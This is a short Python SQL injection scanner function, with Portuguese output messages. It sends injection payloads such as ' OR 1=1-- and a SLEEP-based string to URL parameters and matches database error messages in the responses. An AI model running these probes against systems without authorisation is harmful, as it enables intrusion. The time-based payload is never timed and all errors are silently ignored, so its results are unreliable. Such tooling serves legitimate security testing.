import requests
from urllib.parse import urlencode

SQL_PAYLOADS = [
    "'",
    "\"",
    "' OR 1=1--",
    "\" OR 1=1--",
    "' AND SLEEP(5)--"
]

SQL_ERRORS = [
    "sql syntax",
    "mysql",
    "syntax error",
    "unclosed quotation",
    "postgresql",
    "sqlite",
    "odbc",
    "oracle error"
]


def test_sqli(url, params):
    print("\n[+] Testando SQL Injection")

    findings = []

    for param in params:
        for payload in SQL_PAYLOADS:

            try:
                target = (
                    f"{url}?"
                    f"{urlencode({param: payload})}"
                )

                response = requests.get(
                    target,
                    timeout=10
                )

                content = response.text.lower()

                for error in SQL_ERRORS:
                    if error in content:

                        print(
                            f"[SQLi] "
                            f"Possível SQLi em {param}"
                        )

                        findings.append({
                            "parameter": param,
                            "payload": payload,
                            "evidence": error
                        })

            except Exception:
                pass

    return findings